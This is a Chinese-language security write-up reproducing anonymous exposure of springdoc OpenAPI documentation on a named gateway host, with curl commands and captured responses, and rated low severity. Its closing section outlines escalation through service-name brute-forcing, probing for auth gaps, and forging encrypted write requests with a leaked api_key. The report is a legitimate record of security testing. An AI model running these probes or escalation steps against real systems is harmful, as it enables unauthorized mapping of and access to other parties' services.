# 网关 /v3/api-docs/swagger-config → 内部微服务全量 OpenAPI 匿名泄露

## 前置条件
- 目标为 Spring Boot + springdoc-openapi 网关，`/v3/api-docs/swagger-config` 由 springdoc 自动注册且未加入鉴权链。
- 后端为 Spring Cloud / Eureka 多服务，网关按 `/api/<service>/` 前缀路由。
- 零凭据：不带 Cookie、不带 Authorization、不需要任何签名头。
- Cloudflare 等 CDN 前置不阻断该路径（CDN 侧只做透传）。

## 复现步骤

### 1) 一发定性：读聚合配置
```bash
curl -sk --noproxy '*' -o swcfg.json -w 'HTTP %{http_code} size=%{size_download}\n' \
  https://gqr-api.pocketcoins.co/v3/api-docs/swagger-config
```
实际回显（HTTP/2 200，209B）：
```json
{
  "configUrl": "/v3/api-docs/swagger-config",
  "oauth2RedirectUrl": "https://gqr-api.pocketcoins.co/swagger-ui/oauth2-redirect.html",
  "urls": [{"url": "/api/data_api/v3/api-docs", "name": "data_api"}],
  "validatorUrl": ""
}
```
判据：200 + 小体积 JSON + `urls[]` 非空。一眼拿到：
- 内部服务名（本例 `data_api`，Eureka 服务名风格）；
- 网关路由前缀（`/api/`）；
- 内部文档的完整地址。

注意 `configUrl` 指向自身是 springdoc 的默认自引用，不代表接口受保护。

### 2) 取内部服务完整契约
```bash
curl -sk --noproxy '*' -o data_api.json -w 'HTTP %{http_code} size=%{size_download}\n' \
  https://gqr-api.pocketcoins.co/api/data_api/v3/api-docs
```
实际回显（HTTP/2 200，14384B，节选结构）：
```json
{
  "openapi": "3.1.0",
  "info": {
    "title": "data_api",
    "description": "统计数据查询/同步接口。所有接口需要请求头 Authorization: Bearer {api_key}。",
    "version": "v1"
  },
  "servers": [{"url": "https://gqr-api.pocketcoins.co/api/data_api"}],
  "paths": {
    "/data-overview/sync": {
      "post": {
        "summary": "同步统计数据",
        "requestBody": {
          "content": {"application/json": {"schema": {"$ref": "#/components/schemas/EncryptedWritePayload"}}}
        }
      }
    },
    "/data-overview/query": {
      "get": {
        "parameters": [
          {"name": "country", "in": "query"},
          {"name": "startDate", "in": "query"},
          {"name": "endDate", "in": "query"},
          {"name": "granularity", "in": "query"}
        ]
      }
    }
  },
  "components": {"schemas": {"EncryptedWritePayload": {"...": "加密信封字段说明"}}}
}
```
从这份契约可直接提取的战术情报：
- 鉴权方式：`Authorization: Bearer {api_key}`，全接口统一；
- 写入协议：`EncryptedWritePayload` —— AES-256-GCM 加密业务体 + RSA-OAEP 包裹对称密钥的混合信封，字段语义、编码（base64/hex）、AAD/IV 位置全部在 schema 里写明，等于拿到对接方实现说明；
- 查询协议：`country / startDate / endDate / granularity`，运营统计数据模型与指标命名；
- 路由结构：`servers.url` 给出网关拼接规则，后续任何服务都按 `/api/<service>` 展开。

### 3) 边界对照（必须做，决定影响等级）
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  'https://gqr-api.pocketcoins.co/api/data_api/data-overview/query?country=ke'
# → HTTP/2 401 0B
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  'https://gqr-api.pocketcoins.co/api/demo/v3/api-docs'
# → HTTP/2 401 0B
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  'https://gqr-api.pocketcoins.co/api/gateway/v3/api-docs'
# → HTTP/2 404（24 个常见服务名同样 404，仅 data_api 路由公开）
```
结论：文档面匿名、业务面强制 Bearer → 定级 low，属内部 API 面测绘/协议泄露，不能读数据。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| `/v3/api-docs/swagger-config` 401/403 | springdoc 端点被 Secure 链覆盖（但试 `/v3/api-docs.yaml`、`/v3/api-docs`、`/swagger-ui/swagger-initializer.js` 后缀与路径变体再下结论） |
| 200 但 `urls: []` 或 body 是 HTML | 走了代理/CDN 错误页，或该路径被网关 SPA 兜底；改用 `--noproxy '*'` 或 `--resolve` 直连源站重测 |
| `urls[]` 里的地址 401 | 该服务文档单独加了鉴权；换 `urls[].name` 里其它服务名逐个试 |
| 返回 404 JSON 信封 | 网关只登记了部分服务路由，不代表文档端点不存在；先用其它已知服务名/路径确认网关行为 |
| 伪造 `CF-Connecting-IP`/`X-Forwarded-For` 得到 403 + `error code 1000` | Cloudflare 拦的，不是你被鉴权拦的，不能作为绕过失败结论 |

## 漏洞面扩展思路
1. `swagger-config` 拿到服务名后，用字典（user/order/pay/settle/report/data/gateway/demo/admin）刷 `/api/<name>/v3/api-docs`，逐个确认可匿名读的服务；
2. 对每个可读服务的 paths 做 path×method 匿名矩阵（有些服务只在文档层带 security，业务层漏配，见同类 springdoc 鉴权匹配器绕过条目）；
3. 契约里的加密信封说明可以直接用于离线构造合法写入体，配合泄露的 api_key 泄漏点（前端 bundle / 日志 / 静态桶）即可打通写路径。